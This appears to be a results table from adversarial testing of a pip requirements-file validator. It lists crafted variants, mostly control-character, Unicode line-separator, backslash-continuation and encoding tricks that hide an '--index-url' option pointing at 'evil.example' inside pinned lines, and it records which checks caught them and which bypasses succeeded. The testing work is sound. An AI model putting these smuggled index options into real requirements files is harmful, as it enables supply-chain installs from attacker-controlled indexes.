| direct_at_reference | refused a3 | `pkg @ https://x.example/pkg.whl` |
| editable | refused a3 | `-e .` |
| empty_file | accepted | (none) |
| env_marker | refused a3 | `pkg==1.0 ; python_version < "3"` |
| env_var_in_name | refused a3 | `${PKG}==1.0` |
| env_var_in_version | refused a3 | `pkg==${PKGVER}` |
| epoch_version | accepted | `pkg==1!2.0` |
| extras | refused a3 | `pkg[x]==1.0` |
| hash_option_on_pin | refused a3 | `pkg==1.0 --hash=sha256:…` |
| index_option_at_start | refused a3 | `--index-url https://x.example/` |
| leading_digit_name | accepted | `1abc==1.0` |
| local_label_version | accepted | `pkg==1.0+local.1` |
| nbsp_before_option | refused a1 | `--index-url https://evil.example/simple` |
| nested_requirements | refused a3 | `-r other.txt` |
| no_final_lf_option | refused a3 | `pkg==1.0` then `--index-url …` |
| no_final_lf_pin | accepted | `pkg==1.0` |
| nonascii_in_comment | refused a1 | (none) |
| not_equal | refused a3 | `pkg!=1.0` |
| nul_in_pin | refused a1 | `pkg==1.0\x00` |
| range_specifier | refused a3 | `pkg==1.0,<2` |
| real-lint (`scripts/requirements-lint.txt`) | accepted | seven pins, no option (P-3) |
| real-plan (`scripts/requirements-plan-tests.txt`) | accepted | `pytest==8.3.4` (P-3) |
| space_led_option | refused a3 | `-r other.txt` |
| sr1_comment_line_backslash | refused a2 | `--index-url …` (joined by pip; not hidden) |
| sr1_eof_comment_backslash_no_lf | refused a2 | `pkg==1.0` |
| sr1_eof_trailing_comment_backslash_no_lf | refused a2 | `pkg==1.0` (option hidden in the joined comment) |
| sr1_leading_space_comment_backslash | refused a2 | `--index-url …` |
| sr1_trailing_comment_backslash | refused a2 | `pkg==1.0` (option hidden in the joined comment) |
| sr2_cr_comment_then_option | refused a1 | `--index-url …` |
| sr2_cr_inside_pinned_line | refused a1 | `pkg==1.0`; `--index-url …` |
| sr2_ff_comment_then_option | refused a1 | `--index-url …` |
| sr2_ff_inside_pinned_line | refused a1 | `pkg==1.0`; `--index-url …` |
| sr2_fs_comment_then_option | refused a1 | `--index-url …` |
| sr2_fs_inside_pinned_line | refused a1 | `pkg==1.0`; `--index-url …` |
| sr2_gs_comment_then_option | refused a1 | `--index-url …` |
| sr2_gs_inside_pinned_line | refused a1 | `pkg==1.0`; `--index-url …` |
| sr2_ls_u2028_comment_then_option | refused a1 | `--index-url …` |
| sr2_ls_u2028_inside_pinned_line | refused a1 | `pkg==1.0`; `--index-url …` |
| sr2_nel_comment_then_option | refused a1 | `--index-url …` |
| sr2_nel_inside_pinned_line | refused a1 | `pkg==1.0`; `--index-url …` |
| sr2_ps_u2029_comment_then_option | refused a1 | `--index-url …` |
| sr2_ps_u2029_inside_pinned_line | refused a1 | `pkg==1.0`; `--index-url …` |
| sr2_rs_comment_then_option | refused a1 | `--index-url …` |
| sr2_rs_inside_pinned_line | refused a1 | `pkg==1.0`; `--index-url …` |
| sr2_us_1f_control_inside_comment | refused a1 | (none) |
| sr2_vt_comment_then_option | refused a1 | `--index-url …` |
| sr2_vt_inside_pinned_line | refused a1 | `pkg==1.0`; `--index-url …` |
| tab_between_pin_and_comment | accepted | `pkg==1.0` |
| tab_inside_pin | refused a3 | `pkg\t==1.0` |
| tab_led_option | refused a3 | `--index-url …` |
| trailing_space_before_comment | accepted | `pkg==1.0` |
| triple_equals | refused a3 | `pkg===1.0` |
| upper_and_dots_name | accepted | `Abc.Def_x==1.0` |
| utf16_bom_option | refused a1 | `--index-url …` |
| utf16_bom_pin | refused a1 | `pkg==1.0` |
| whitespace_only_lines | accepted | (none) |

Counts: 79 variants (2 real files and 77 adversarial). 56 refused by a1, a2 or a3. 23 accepted. Of the accepted, 4 are read by pip as text that is not a pin: 2 PEP 263 option variants (BYPASS, F-1) and the cp037 and utf-16 decoding divergences (F-1). The archive-suffix variants (F-2) are accepted and read as pins by pip unless a file of that name exists, so they are not counted here. The three coding controls (line 3, leading space, uppercase key) are accepted with no effect, as expected.
